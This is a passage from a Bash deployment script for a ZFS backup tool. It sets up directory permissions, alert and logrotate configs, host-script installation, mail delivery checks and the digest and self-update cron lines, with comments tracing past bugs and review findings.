    alert_dir_chgrp "$ALERT_SHARED_DIR" "$ALERT_GROUP" "$PAIR_GATE_STATE_DIR"
    # 2775: setgid, so every file created here inherits the group and stays
    # writable by the other account no matter which one created it.
    chmod 2775 "$ALERT_SHARED_DIR" "$ALERT_SHARED_DIR/notify-state"
    log "shared alert dir $ALERT_SHARED_DIR (2775 root:$ALERT_GROUP)"
    # B16 (#196, owner 2026-12-08 "B": by itself at every update): hidden templates of older
    # versions go -- records naming one get no template, the files move to
    # <template dir>.retired-DATE. Idempotent; before record_protect_all, which then
    # re-checks the rewritten records' access.
    if _mt_out=$("$REPO_DIR/zfs-backup.sh" migrate-templates 2>&1); then
        case "$_mt_out" in
            *'nothing to do'*) ;;
            *) while IFS= read -r _l; do log "templates: $_l"; done <<< "$_mt_out" ;;
        esac
    else
        warn "templates: the hidden-template migration did not finish -- $(printf '%s' "$_mt_out" | tail -1)"
    fi
    # B17 (#199a): a snapshots-only local relationship from before 1.0.48 has no dst line
    # and a [defaults] dst made its cron a copy (field 2026-12-07). Its sections get a blank
    # dst and its cron is re-rendered through the ordinary install door. Idempotent.
    if _mt_out=$("$REPO_DIR/zfs-backup.sh" migrate-nocopy 2>&1); then
        case "$_mt_out" in
            *'nothing to do'*) ;;
            *) while IFS= read -r _l; do log "no-copy: $_l"; done <<< "$_mt_out" ;;
        esac
    else
        warn "no-copy: the snapshot-only migration did not finish -- $(printf '%s' "$_mt_out" | tail -1)"
    fi
    # Owner note #70 (2026-12-02): a relationship record is readable by the account
    # it names, by a POSIX ACL on that account's UID (record_protect, lib-record.sh;
    # REV-20261202-B03 round 3), so that account's GUI and `status` see its
    # relations. Every deploy runs this: it drops the group grant of rounds 1-2 and
    # any stale entry, and a record it cannot grant stays root-only, said on stderr.
    _rp_n=$(record_protect_all "${CLIENTS_DIR:-/etc/zfs-snapshot-all/clients}")
    [ "${_rp_n:-0}" -eq 0 ] || log "relationship records: $_rp_n changed (ACL for the account each one names, or root-only)"

    # REV-20260803-035: one fixed, persistent, root:zfsalert lock directory --
    # NOT /run (tmpfs, and a writability-based fallback is exactly the bug
    # this replaces). Root and the delegated account (added to $ALERT_GROUP
    # by Phase 8 below) both resolve and can write to this exact path, so a
    # lock keyed by target user is finally a lock shared by whoever might
    # write that user's crontab, not one namespace per caller.
    mkdir -p "$CRON_LOCK_DIR"
    chgrp "$ALERT_GROUP" "$CRON_LOCK_DIR"
    # 2775, NOT sticky (REV-20261206-B03): with the sticky bit and fs.protected_regular=2
    # (Debian 13) root may not open a lock file an account created first -- measured on the lab,
    # 2026-12-06. The sticky bit was there for the inventory, which has its own directory now.
    chmod 2775 "$CRON_LOCK_DIR"
    log "shared cron lock dir $CRON_LOCK_DIR (2775 root:$ALERT_GROUP)"
    cron_lock_files_repair "$CRON_LOCK_DIR" "$ALERT_GROUP"
    # REV-20261206-B03: the cross-account job inventory -- root's lock, every account's job list,
    # the index of accounts -- in its own root-owned 3775 directory directly under /var/lib
    # (lib-cron.sh: CRON_INVENTORY_DIR). Not under $ALERT_SHARED_DIR: that one is 2775 without the
    # sticky bit, so a group member could rename the inventory's directory away, and lib-cron
    # refuses an inventory under it (lab, 2026-12-06: every delegated install of a new job refused).
    # 3775: a member may create its own list there but not delete or rename another's, nor the lock.
    mkdir -p "$CRON_INVENTORY_DIR"
    chown root "$CRON_INVENTORY_DIR"
    chgrp "$ALERT_GROUP" "$CRON_INVENTORY_DIR"
    chmod 3775 "$CRON_INVENTORY_DIR"
    log "cron inventory dir $CRON_INVENTORY_DIR (3775 root:$ALERT_GROUP)"
    # REV-20261206-B02 F2: a delegated account cannot read root's crontab, so its install
    # compares against the job names root published there -- and refuses without them.
    # Publish them on every deploy (an empty list when root has no crontab).
    # As root that is every account's list and the index of accounts (round 3): the migration of
    # accounts that installed before the lists existed, and the root-owned inventory lock.
    CRON_INVENTORY_DIR="$CRON_INVENTORY_DIR" bash ./gen-cron.sh --publish-inventory \
        || warn "could not publish the cron job lists to $CRON_INVENTORY_DIR -- an install by a delegated account will refuse until 'gen-cron.sh --publish-inventory' runs as root"
fi

# ------------------------------------------------------------------------------
log "Phase 4a: update-control state (rollback bookkeeping, root-private)"
# ------------------------------------------------------------------------------
# Deliberately NOT inside $ALERT_SHARED_DIR (REV-20260729-004 F1): that
# directory is 2775 root:$ALERT_GROUP on purpose so the delegated account above
# can queue alert data, and group-write on the directory would also let it
# remove or replace previous-revision/update-hold -- undoing an administrator's
# rollback. This lives under /root instead, for the same reason notify-fail's
# own scripts do (see the note at the top of Phase 4).
if [ "$CHECK_ONLY" -eq 1 ]; then
    if [ -L "$UPDATE_STATE_DIR" ]; then
        warn "  $UPDATE_STATE_DIR is a symlink -- --self-update/--rollback/--resume-updates would all refuse to run"
    elif [ -d "$UPDATE_STATE_DIR" ]; then
        _mode=$(stat -c '%a' "$UPDATE_STATE_DIR" 2>/dev/null)
        log "  $UPDATE_STATE_DIR present ($(stat -c '%a %U:%G' "$UPDATE_STATE_DIR" 2>/dev/null))"
        if [ -n "$_mode" ] && [ $(( 0${_mode} & 0022 )) -ne 0 ]; then
            warn "  $UPDATE_STATE_DIR is group- or world-writable (mode $_mode) -- a delegated account could tamper with rollback state"
        fi
    else
        log "  $UPDATE_STATE_DIR not created yet -- the first --self-update/--rollback creates it 0700 root:root"
    fi
else
    # One-time migration: earlier deploys defaulted this to $ALERT_SHARED_DIR
    # (F1). A host that already recorded a rollback point, or worse is
    # currently HELD after a real --rollback, must not silently lose that just
    # because this fix moved the default elsewhere -- that would either strand
    # an operator's hold-removal instructions or (for previous-revision) quietly
    # discard a working rollback point with no warning.
    if [ "$ALERT_SHARED_DIR" != "$UPDATE_STATE_DIR" ]; then
        for _f in previous-revision update-hold; do
            _old="$ALERT_SHARED_DIR/$_f"
            _new="$UPDATE_STATE_DIR/$_f"
            if [ -f "$_old" ] && [ ! -L "$_old" ] && [ ! -e "$_new" ]; then
                if ensure_update_state_dir && mv -n "$_old" "$_new" 2>/dev/null; then
                    log "migrated $_old -> $_new (REV-20260729-004 F1: update-control state is no longer inside the group-writable alert dir)"
                else
                    warn "could not migrate $_old to $_new -- check manually, a rollback point or hold may be stranded"
                fi
            fi
        done
    fi
    ensure_update_state_dir         && log "update-control state dir $UPDATE_STATE_DIR ($(stat -c '%a %U:%G' "$UPDATE_STATE_DIR" 2>/dev/null))"         || warn "  could not prepare $UPDATE_STATE_DIR as a safe, root-private directory -- --self-update/--rollback/--resume-updates will all refuse to run until this is fixed manually"
fi

ALERT_CONF="/etc/zfs-alert.conf"
OLD_ALERT_CONF="/root/scripts/zfs-alert.conf"
OLD_QUEUE="/root/scripts/alert-queue.log"
if [ "$CHECK_ONLY" -eq 0 ]; then
    # Migrate a host that was set up before the split. Move, don't copy: two
    # readable configs would be two sources of truth, and the scripts prefer
    # /etc, so a stale /root copy would silently do nothing while looking live.
    if [ -f "$OLD_ALERT_CONF" ] && [ ! -f "$ALERT_CONF" ]; then
        sed -e "s#^ZFS_ALERT_QUEUE=.*#ZFS_ALERT_QUEUE=$ALERT_SHARED_DIR/alert-queue.log#" \
            -e "s#^ZFS_ALERT_STATE_DIR=.*#ZFS_ALERT_STATE_DIR=$ALERT_SHARED_DIR/notify-state#" \
            "$OLD_ALERT_CONF" > "$ALERT_CONF" && rm -f "$OLD_ALERT_CONF"
        chmod 0644 "$ALERT_CONF"
        log "migrated $OLD_ALERT_CONF -> $ALERT_CONF (queue/state repointed at $ALERT_SHARED_DIR)"
    fi
    # Anything already queued must ride along, or the next digest reports a
    # quiet day that was not quiet.
    if [ -s "$OLD_QUEUE" ]; then
        cat "$OLD_QUEUE" >> "$ALERT_SHARED_DIR/alert-queue.log" && rm -f "$OLD_QUEUE"
        chgrp "$ALERT_GROUP" "$ALERT_SHARED_DIR/alert-queue.log" 2>/dev/null
        chmod 0664 "$ALERT_SHARED_DIR/alert-queue.log" 2>/dev/null
        log "migrated queued findings from $OLD_QUEUE"
    fi
    # An existing queue may predate the umask fix and be 0644, which locks out
    # whichever account did not happen to create it. Cheap to correct every run.
    if [ -f "$ALERT_SHARED_DIR/alert-queue.log" ]; then
        chgrp "$ALERT_GROUP" "$ALERT_SHARED_DIR/alert-queue.log" 2>/dev/null
        chmod 0664 "$ALERT_SHARED_DIR/alert-queue.log" 2>/dev/null
    fi
fi

if [ "$CHECK_ONLY" -eq 1 ]; then
    if [ -r "$ALERT_CONF" ]; then
        log "  $ALERT_CONF present (mode: $(sed -n 's/^ZFS_ALERT_MODE=\([a-z]*\).*/\1/p' "$ALERT_CONF" | head -1))"
    else
        warn_fix "  $ALERT_CONF missing -- alerting falls back to built-in defaults (daily)"
    fi
elif [ -e "$ALERT_CONF" ]; then
    log "$ALERT_CONF exists -- NOT overwritten (it is yours to edit; current mode: $(sed -n 's/^ZFS_ALERT_MODE=\([a-z]*\).*/\1/p' "$ALERT_CONF" | head -1))"
    # #54 (a firm's host 2026-11-24): an explicit --email=X next to an existing config
    # changed nothing, while the test mail went to X -- the operator saw "it arrived"
    # and the alerts kept going to the saved address. Say so, with the one command.
    if [ "$NOTIFY_EMAIL_GIVEN" = 1 ] && [ -x "${REPO_DIR:-}/zfs-backup.sh" ]; then
        _saved_to=$("$REPO_DIR/zfs-backup.sh" settings get alerts.email 2>/dev/null | tail -1)
        case "$_saved_to" in
            ''|*[[:space:]]*) ;;
            "$NOTIFY_EMAIL") ;;
            *) warn "--email=$NOTIFY_EMAIL is NOT saved: alerts go to $_saved_to (the existing configuration wins);"
               warn "    a test mail sent to $NOTIFY_EMAIL proves only that address. To change where alerts go:"
               warn "    $REPO_DIR/zfs-backup.sh settings set alerts.email=$NOTIFY_EMAIL --yes" ;;
        esac
        unset _saved_to
    fi
else
    FIRST_TIME_SETUP=1
    cat > "$ALERT_CONF" <<EOF
# zfs-alert.conf -- how this host reports backup problems.
# Sourced by notify-fail.sh, notify-warn.sh and alert-digest.sh. Plain shell:
# VAR=value, no spaces around '='. Re-running deploy.sh never
# overwrites this file, so local changes survive an upgrade.
#
# ---------------------------------------------------------------------------
#  ZFS_ALERT_MODE   daily | immediate      <-- THE ONE TO CHANGE
# ---------------------------------------------------------------------------
#   daily      (default) findings are queued and alert-digest.sh sends exactly
#              ONE mail per host per day, covering alerts and warnings
#              together. A day with nothing to report sends no mail at all.
#              Chosen because at fleet scale a mail per finding is a stream the
#              operator starts filtering away.
#
#   immediate  every ALERT mails the moment it happens. SET THIS WHILE BRINGING
#              A HOST UP: a job you misconfigured today is a five-minute fix if
#              you hear about it within the hour, and a lost night of backups if
#              you read about it in tomorrow's digest. Switch back to daily once
#              the host has run clean for a few days.
#              Known cost, and the reason daily is the default: the rate limit
#              is per MESSAGE, so two different jobs failing in the same cron
#              tick send two separate mails at the same second.
#
# In immediate mode a finding is NOT also queued, so it is never reported twice.
ZFS_ALERT_MODE=${ALERT_MODE}

# Same choice for WARNING-tier findings ("getting stale", not yet critical).
# Leave on daily unless you have a specific reason: warnings are by definition
# the ones that are not urgent, and making them immediate is how an inbox that
# gets read turns into one that gets filtered.
ZFS_WARN_MODE=daily

# Where alerts go. Changing it here changes it for all three scripts at once.
ZFS_ALERT_EMAIL=${NOTIFY_EMAIL}

# Immediate mode only: seconds before the SAME message may mail again.
# Ignored entirely in daily mode (the digest de-duplicates by counting instead).
ZFS_ALERT_COOLDOWN=14400

# Immediate mode only: where the per-message cooldown timestamps live.
ZFS_ALERT_STATE_DIR=${ALERT_SHARED_DIR}/notify-state

# Queue file used by daily mode. The digest consumes it and deletes it; if mail
# delivery fails the findings are put back rather than dropped.
ZFS_ALERT_QUEUE=${ALERT_SHARED_DIR}/alert-queue.log

# ---------------------------------------------------------------------------
#  THE PERIODIC REPORT -- the mail you get when NOTHING is wrong
# ---------------------------------------------------------------------------
# The digest is not only an alarm. On a host with no findings it still sends
# the current state and the run figures, and those are what an admin actually
# reads: last run, counts, przyrost, transfer, timings. Both knobs below are
# read from THIS file -- they are ordinary shell variables like the ones above.

# How many days of runs the table covers. Independent of how often the mail is
# sent: a weekly mail with a 30-day window is a perfectly good monthly trend.
#ZFS_DIGEST_DAYS=7

# When a host with NOTHING to report still mails that report.
#
#   mon..sun   that weekday (default: mon)
#   monthly    the 1st of the month
#   1..28      that day of the month
#   daily      every day
#   off        never
#
# It governs ONLY the mail that has nothing to say. A day WITH findings sends
# the digest whatever this says, because suppressing an alert on a schedule is
# not a cadence, it is a lost alert.
#
# \`off\` is honoured and is the one value that costs a guarantee: with no quiet
# mail there is no interval in which silence can be told apart from a dead MTA.
# That failure is why this exists -- pve9 reported nothing for MONTHS in 2026
# and from the inbox it looked exactly like a host with no findings.
#ZFS_DIGEST_QUIET=mon

# When the daily mail goes out. This is the cron SCHEDULE, so it lives in the
# crontab, not here -- gen-cron.sh emits it (DIGEST_SCHEDULE, default 0 7 * * *).
EOF
    chmod 0644 "$ALERT_CONF"
    log "created $ALERT_CONF (ZFS_ALERT_MODE=$ALERT_MODE)"
fi

LOGROTATE_CONF="/etc/logrotate.d/zfs-snapshot-all"
LOGROTATE_MARKER="# zfs-snapshot-all logrotate v1"
if [ "$CHECK_ONLY" -eq 1 ]; then
    if [ -f "$LOGROTATE_CONF" ]; then log "  $LOGROTATE_CONF present"; else warn_fix "  $LOGROTATE_CONF missing -- cron.log grows without bound"; fi
elif [ -e "$LOGROTATE_CONF" ] && grep -qF "$LOGROTATE_MARKER" "$LOGROTATE_CONF" 2>/dev/null; then
    log "$LOGROTATE_CONF already current, leaving it alone"
else
    # Measured before writing this: ~0.1 MB/day, i.e. 4-56 MB after 200-500 days,
    # and ZFS compresses that ~11x on disk. So rotation is for bounded worst case
    # and quick greps, NOT for space -- and retention stays LONG on purpose,
    # because diagnosing a backup problem means comparing runs weeks apart.
    #
    # The file list is explicit, never /root/scripts/*.log: alert-queue.log and
    # warn-queue.log live there too and are STATE, not logs. Rotating them would
    # move the queue out from under alert-digest.sh and silently discard every
    # finding waiting to be mailed.
    #
    # No copytruncate: each cron line opens its log fresh via 2>>, so a plain
    # rename is safe -- a job running across the rotation just finishes writing
    # into the .1 file. copytruncate would be strictly worse here, since it can
    # lose whatever is written during the copy window.
    cat > "$LOGROTATE_CONF" <<EOF
$LOGROTATE_MARKER -- managed by deploy.sh, re-run it to update.
# Deliberately NOT a *.log glob: the alert queue lives in the same directory and
# is state, not a log -- rotating it would throw away queued findings.
/root/scripts/cron.log
/root/scripts/git-pull.log
/root/scripts/zfs-snapshot-stats.log
{
    monthly
    rotate 24
    maxsize 50M
    compress
    delaycompress
    notifempty
    missingok
    create 0644 root root
}
EOF
    chmod 0644 "$LOGROTATE_CONF"
    log "created $LOGROTATE_CONF (monthly, keep 24, compressed)"
fi

if [ "$CHECK_ONLY" -eq 0 ] && command -v logrotate >/dev/null; then
    logrotate --debug "$LOGROTATE_CONF" >/dev/null 2>&1 \
        && log "  logrotate config parses cleanly" \
        || warn "  logrotate rejected $LOGROTATE_CONF -- check it manually"
fi

# ------------------------------------------------------------------------------
# THE SCRIPTS A HOST RUNS ARE FILES IN THE CHECKOUT, NOT HEREDOCS (2026-09-03).
# notify-fail.sh, notify-warn.sh, alert-digest.sh and check-pool-capacity.sh
# used to be generated right here from unquoted heredocs: some 1,350 lines of
# shell in which every runtime '$' had to be written '\$', a backtick inside a
# COMMENT ran a command as root at install time (REV-20260902-133, twice), and
# "current" meant a version marker a human remembered to bump -- or did not,
# and every host kept the old copy while deploy reported it current. They live
# in hostscripts/ now, complete and runnable as they stand, and are installed
# by copying: current means byte-identical to the checkout, so there is
# nothing to expand and nothing to bump. Their shared config/env preamble,
# once a variable interpolated into three of them, is hostscripts/alert-env.sh,
# installed beside them and sourced at run time.
HOST_SCRIPTS_DIR="$_DEPLOY_DIR/hostscripts"
host_script_ensure() {   # <name> <target> <mode> <what is lost without it> <what an old copy gets wrong>
    local name="$1" target="$2" mode="$3" missing="$4" outdated="$5"
    local src="$HOST_SCRIPTS_DIR/$name"
    [ -r "$src" ] || die "cannot read $src -- this checkout is incomplete; $target is installed from it"
    # "Current" is the file itself, not a marker in it: byte-identical to the
    # checkout, and runnable when it is meant to be run.
    local current=0
    if [ -e "$target" ] && cmp -s "$src" "$target"; then
        if [ "$mode" = 0755 ]; then [ -x "$target" ] && current=1; else current=1; fi
    fi
    if [ "$CHECK_ONLY" -eq 1 ]; then
        if [ ! -e "$target" ]; then
            AUDIT_KIND=fix warn "  $target missing -- $missing"
        elif [ "$current" -eq 1 ]; then
            log "  $target present (current)"
        else
            AUDIT_KIND=fix warn "  $target present but not the checkout's copy ($outdated) -- re-run $NOCHECK_HINT to upgrade"
        fi
        return 0
    fi
    if [ "$current" -eq 1 ]; then
        log "$target already current, leaving it alone"
        return 0
    fi
    [ -e "$target" ] && log "$target is not the checkout's copy -- upgrading ($outdated)"
    install -m "$mode" "$src" "$target" || die "could not install $target from $src"
    log "installed $target from hostscripts/$name"
}

ALERT_ENV_FILE="/root/scripts/alert-env.sh"
host_script_ensure alert-env.sh "$ALERT_ENV_FILE" 0644 \
    "notify-fail.sh, notify-warn.sh and alert-digest.sh refuse to start without it" \
    "config/env precedence rule"

NOTIFY_SCRIPT="/root/scripts/notify-fail.sh"
host_script_ensure notify-fail.sh "$NOTIFY_SCRIPT" 0755 \
    "job failures would be silent" \
    "queue path, cooldown, or mails immediately"

# The delivery smoke test used to run on EVERY invocation. Re-running deploy.sh
# is the normal way to upgrade the alert scripts, so every upgrade sent one mail
# per host: four hosts upgraded three times in an afternoon put twelve messages
# in the operator's inbox, none of which said anything about backups. That is
# the very mailbox the one-mail-per-day rule exists to protect.

# The verdict runs in EVERY mode, before the send decision: --check-only exists
# to answer "is this host healthy", and "its alerts cannot leave the building"
# belongs in that answer even though nothing is being installed. It is also the
# only report a host gets on a re-run, where the test mail is deliberately
# skipped.
if [ -n "$SMTP_RELAY" ]; then
    if [ "$CHECK_ONLY" -eq 1 ]; then
        if smtp_port_open "${SMTP_RELAY%%:*}" "$(case "$SMTP_RELAY" in *:*) echo "${SMTP_RELAY#*:}" ;; *) echo 587 ;; esac)"; then
            log "  mail relay $SMTP_RELAY answers on its port -- a run $NOCHECK_HINT would configure postfix for it"
        else
            warn "  mail relay $SMTP_RELAY: no connection from this host (firewall, wrong port or name?)"
        fi
        if ! command -v postconf >/dev/null 2>&1 && mta_present; then
            warn "  this host's mail goes through $(mta_name): a run $NOCHECK_HINT would refuse --smtp-relay (it configures postfix and does not replace another MTA)"
        fi
    elif smtp_relay_setup; then
        # #R4: mails stuck on the old route go out over the new one before the test mail.
        mail_queue_flush
        # A new route is exactly what the test mail is for, set up or not.
        SEND_TEST_MAIL=1
        MAIL_PROBE_WAIT=20
    fi
fi
SMTP_PASSWORD=""

alert_delivery_verdict || true
# #R2: with no relay, can mail reach the recipient's server on port 25 at all (every run, warn counts).
mail_direct_route_check "$(mail_effective_recipient)" || true

# THE INSTALLATION IN EVERY MAIL (owner 2026-11-25, a hundred collectors): --site writes
# alerts.site; without one, the host's full name alone tells the firms apart, and the run
# says so once.
if [ "$CHECK_ONLY" -eq 0 ] && [ -x "${REPO_DIR:-}/zfs-backup.sh" ]; then
    if [ -n "$ALERT_SITE" ]; then
        case "$ALERT_SITE" in
            *[!A-Za-z0-9._-]*) warn "--site='$ALERT_SITE': only letters, digits, . _ - -- not set" ;;
            *) "$REPO_DIR/zfs-backup.sh" settings set "alerts.site=$ALERT_SITE" --yes >/dev/null 2>&1                    && log "mail: installation name '$ALERT_SITE' (alerts.site) -- in every sender and subject"                    || warn "could not set alerts.site=$ALERT_SITE (zfs-backup.sh settings set)" ;;
        esac
    else
        _site=$("$REPO_DIR/zfs-backup.sh" settings get alerts.site 2>/dev/null | tail -1)
        # #64: unset is a valid state now (the full host name names the mails), so it is said, not warned.
        case "$_site" in ''|-) log "no firm name for mails: subjects and senders carry the full host name. To put a firm in front of it: --site=FIRM, or zfs-backup settings set alerts.site FIRM (F10)" ;; esac
    fi
fi

if [ "$CHECK_ONLY" -eq 1 ]; then
    log "skipping the test email (check-only)"
elif [ "$SEND_TEST_MAIL" -eq 0 ] && [ "$FIRST_TIME_SETUP" -eq 0 ]; then
    log "skipping the test email (host already set up -- pass --test-mail to force one)"
elif command -v mail >/dev/null; then
    alert_delivery_probe "$(mail_effective_recipient)" || true
else
    warn "no 'mail' command -- install mailutils/postfix, then re-run this script, or create $NOTIFY_SCRIPT manually"
fi

# ------------------------------------------------------------------------------
log "Phase 4b: notify-warn.sh + alert-digest.sh (the daily digest)"
# ------------------------------------------------------------------------------
# Companion to notify-fail.sh: CRITICAL/BROKEN monitor findings still mail
# immediately (rate-limited, Part 4 above). WARNING findings ("getting stale",
# past monitor_warn but not yet monitor_crit) are not urgent enough to
# interrupt anyone, so notify-warn.sh only queues them; alert-digest.sh mails
# one summary per day and is silent if nothing queued. gen-cron.sh wires both
# into the crontab on its own (WARN_SCRIPT/DIGEST_SCRIPT/DIGEST_SCHEDULE) --
# this part only makes sure the two scripts exist on disk.
WARN_SCRIPT="/root/scripts/notify-warn.sh"
host_script_ensure notify-warn.sh "$WARN_SCRIPT" 0755 \
    "WARNING monitor lines would error out" \
    "queue path"

DIGEST_SCRIPT="/root/scripts/alert-digest.sh"
host_script_ensure alert-digest.sh "$DIGEST_SCRIPT" 0755 \
    "findings would queue forever and never be seen" \
    "queue path, sections, or WARN-only"

# The digest's cron line belongs HERE, in the host block, not in a relationship's
# generated block. Found live on pve9, 2026-08-22: 15 findings had been queued
# since the previous day and `alert-digest` appeared in ZERO crontabs, so nothing
# was ever going to drain them.
#
# The cause was a boundary, not a bug in any one line. gen-cron.sh emitted the
# digest inside the block it generates for a relationship, and only when that
# block had monitor lines. The design around it is right and unchanged -- ONE
# digest per host, run by root, reading the queue BOTH accounts write, and a
# delegated account deliberately opting out because alert-digest.sh is never
# copied to it. But put those together and a host whose only relationship lives
# in a delegated account has every party correctly declining to schedule it.
# pve9 is exactly that host, and the fleet has been moving that way since the
# root -> delegated-account migration.
#
# So: the digest is a HOST-level job, like the capacity check and the auto-pull
# beside it, and it is installed the same way -- adopt, not ensure, so an
# operator who moved it to 06:00 keeps 06:00; only the line's LOCATION is this
# run's business. This also collapses the other half of the same boundary: pve1
# carried the line TWICE (a residual copy here from an older deploy plus the
# generated one), two runs at 07:00 racing for the same queue file.
# The time comes from the host settings file ([alerts] digest_time, F10 in the GUI);
# an existing line is still ADOPTED as it stands -- `zfs-backup.sh settings set`
# is what rewrites it when the setting changes.
_sched_digest="$(settings_time_to_cron "$(settings_get alerts.digest_time 07:00)" 2>/dev/null)" || _sched_digest="0 7 * * *"
DIGEST_LINE="${_sched_digest:-0 7 * * *} $DIGEST_SCRIPT 2>>/root/scripts/cron.log"
if [ "$CHECK_ONLY" -eq 1 ]; then
    if ! crontab -l 2>/dev/null | grep_q -F "$DIGEST_SCRIPT"; then
        warn_fix "digest cron line MISSING -- findings would queue forever and nobody would ever be told"
    elif ! crontab -l 2>/dev/null | sed -n "/^# BEGIN $CRON_HOST_BLOCK/,/^# END $CRON_HOST_BLOCK/p" | grep_q -F "$DIGEST_SCRIPT"; then
        warn_fix "digest cron line is present but LOOSE, outside the '$CRON_HOST_BLOCK' block -- a plain run adopts it into the block, keeping its current schedule"
    else
        log "digest cron line already in the '$CRON_HOST_BLOCK' block"
    fi
else
    if cron_block_adopt_line root "$CRON_HOST_BLOCK" "$DIGEST_SCRIPT" "$DIGEST_LINE" "$CRON_HOST_TAIL"; then
        if [ "${CRON_CHANGED:-0}" -eq 0 ]; then
            log "digest cron line already in the '$CRON_HOST_BLOCK' block, leaving it alone"
        elif [ "${CRON_ADOPTED:-0}" -gt 0 ]; then
            log "moved the digest cron line into the '$CRON_HOST_BLOCK' block (schedule unchanged)"
        else
            log "added digest cron line: $DIGEST_LINE"
        fi
    else
        warn "could not install the digest cron line: $CRON_ERR -- findings will queue and nobody will be told"
    fi
fi

# ------------------------------------------------------------------------------
# GIT 2.30.2 CANNOT FETCH FROM GITHUB OVER HTTP/2, AND SAYS THE WRONG THING.
#
# Measured on pve0 and pve1, 2026-09-02. `git fetch` ended in "could not read
# Username for https://github.com" -- which reads as a credentials problem and
# is not one: the repository is public and curl against the very same endpoint
# returned 200 with a correct ref listing (the fresh merge was visible in it).
# The honest error is the second line, "expected flush after ref listing".
#
# Negative control: `git -c http.version=HTTP/1.1 fetch` pulled 7243054..1dbddbf,
# and a plain `git fetch` failed again on the very next call.
#
# The symptom misleads twice over: do_self_update returns early on a failed
# fetch, so the hourly log carries no failure on its summary line -- the host
# sits on a stale revision while the log looks calm. Both hosts had been stuck
# for hours.
#
# Set only when the admin has not chosen a value, and scoped to the checkout
# this script manages -- never --global. Debian 11 ships 2.30.2 and this fleet
# is Proxmox on Debian, so the affected version is the common case here, not
# the exception.
if [ -d "$REPO_DIR/.git" ] && [ -z "$(git -C "$REPO_DIR" config --get http.version 2>/dev/null)" ]; then
    if git -C "$REPO_DIR" config http.version HTTP/1.1 2>/dev/null; then
        log "  pinned http.version=HTTP/1.1 on $REPO_DIR (git over HTTP/2 fails against GitHub on git 2.30.x, reporting it as a missing username)"
    else
        warn "  could not set http.version on $REPO_DIR -- if hourly updates report 'could not read Username', set it manually: git -C $REPO_DIR config http.version HTTP/1.1"
    fi
fi

log "Phase 5: auto-pull cron line (keeps this host's copy in sync with GitHub)"
# ------------------------------------------------------------------------------
# This host follows the moving `main` branch, hourly, and the backup jobs then
# run whatever that pull brought in, as root. That is REV-20260729-001 F4, and
# the owner has accepted it deliberately: the alternative -- pinning production
# to a tag -- costs a manual step on every fix, and this fleet is administered
# from a phone. Hand-copying scripts instead has already broken --ff-only here
# once, permanently, on one host.
#
# What the finding asked for and is NOT waived: knowing which revision is live,
# and being able to go back and STAY back. Both live in --self-update /
# --rollback / --resume-updates above; cron just calls the first one.
#
# REV-20260730-001 F1: cron must invoke a copy of the update-control logic
# that a rollback of $REPO_DIR cannot touch. Deploy update-control.sh (repo
# root) into $UPDATE_STATE_DIR -- root-private, outside $REPO_DIR -- and point
# the cron line at THAT copy once it exists. Never done under --check-only
# (nothing is installed/modified in that mode).
UPDATE_CONTROL_SRC="$REPO_DIR/update-control.sh"
UPDATE_CONTROL_DEPLOYED=0
if [ "$CHECK_ONLY" -eq 1 ]; then
    [ -x "$DEPLOYED_UPDATE_CONTROL" ] || warn_fix "update-control.sh not yet deployed to $DEPLOYED_UPDATE_CONTROL -- re-run $NOCHECK_HINT so rollback stays enforced across a future version-boundary rollback (REV-20260730-001 F1)"
elif [ -r "$UPDATE_CONTROL_SRC" ]; then
    if ensure_update_state_dir; then
        _uc_tmp=$(mktemp "$UPDATE_STATE_DIR/.tmp.XXXXXX" 2>/dev/null)
        if [ -n "$_uc_tmp" ] \
            && sed -e "s#__REPO_DIR__#$REPO_DIR#g" -e "s#__UPDATE_STATE_DIR__#$UPDATE_STATE_DIR#g" "$UPDATE_CONTROL_SRC" > "$_uc_tmp" 2>/dev/null \
            && chmod 0700 "$_uc_tmp" \
            && mv -f "$_uc_tmp" "$DEPLOYED_UPDATE_CONTROL" 2>/dev/null; then
            UPDATE_CONTROL_DEPLOYED=1
            log "deployed update-control.sh to $DEPLOYED_UPDATE_CONTROL"
        else
            rm -f "$_uc_tmp" 2>/dev/null
            warn "could not deploy update-control.sh to $DEPLOYED_UPDATE_CONTROL -- automatic updates will keep using the bootstrap logic built into $REPO_DIR/deploy.sh, which a rollback CAN revert (REV-20260730-001 F1)"
        fi
    else
        warn "could not deploy update-control.sh -- $UPDATE_STATE_DIR is not safe to use (see above)"
    fi
else
    warn "$UPDATE_CONTROL_SRC not found in this checkout -- automatic updates will keep using the bootstrap logic built into deploy.sh (older revision checked out?)"
fi
[ -x "$DEPLOYED_UPDATE_CONTROL" ] && [ ! -L "$DEPLOYED_UPDATE_CONTROL" ] && UPDATE_CONTROL_DEPLOYED=1

# [update] time in the host settings file (F10 in the GUI): the minute of the hourly pull.
_sched_pull="$(settings_time_to_cron "$(settings_get update.time :15)" 2>/dev/null)" || _sched_pull="15 * * * *"
case "$_sched_pull" in *" * * * *") ;; *) _sched_pull="15 * * * *" ;; esac
if [ "$UPDATE_CONTROL_DEPLOYED" -eq 1 ]; then
    PULL_LINE="$_sched_pull $DEPLOYED_UPDATE_CONTROL --self-update >>/root/scripts/git-pull.log 2>&1"
else
    PULL_LINE="$_sched_pull $REPO_DIR/deploy.sh --self-update >>/root/scripts/git-pull.log 2>&1"
fi
# Matches every shape this line has ever had for THIS repo: the original bare
# `git pull`, the rev-parse-then-pull version from 75bf956, the deploy.sh-direct
# version, and the current update-control.sh-wrapper version -- scoped to
# $REPO_DIR/$UPDATE_STATE_DIR so it can never match an unrelated cron line that
# merely happens to contain the substring "--self-update" (REV-20260729-004
# F4: the previous version checked `grep -qF -- "--self-update"` globally,
# with no anchor at all).
is_this_repo_updater_line() {
    case "$1" in
        *"$REPO_DIR/deploy.sh --self-update"*) return 0 ;;
        *"$UPDATE_STATE_DIR/update-control.sh --self-update"*) return 0 ;;
        *"cd $REPO_DIR"*"git pull --ff-only origin main"*) return 0 ;;
    esac
    return 1
}
mapfile -t _existing_cron_lines < <(crontab -l 2>/dev/null)
_match_count=0
_exact_count=0
for _l in "${_existing_cron_lines[@]:-}"; do
    [ -n "$_l" ] || continue
    if is_this_repo_updater_line "$_l"; then
        _match_count=$((_match_count + 1))
        [ "$_l" = "$PULL_LINE" ] && _exact_count=$((_exact_count + 1))
    fi
done

# "Already current" now means current AND in the block. Without the second half
# the line on every existing host -- correct in content, loose in position --
# would take the leave-it-alone branch forever and never be adopted, which is
# the entire point of this slice.
_in_block=0
if crontab -l 2>/dev/null \
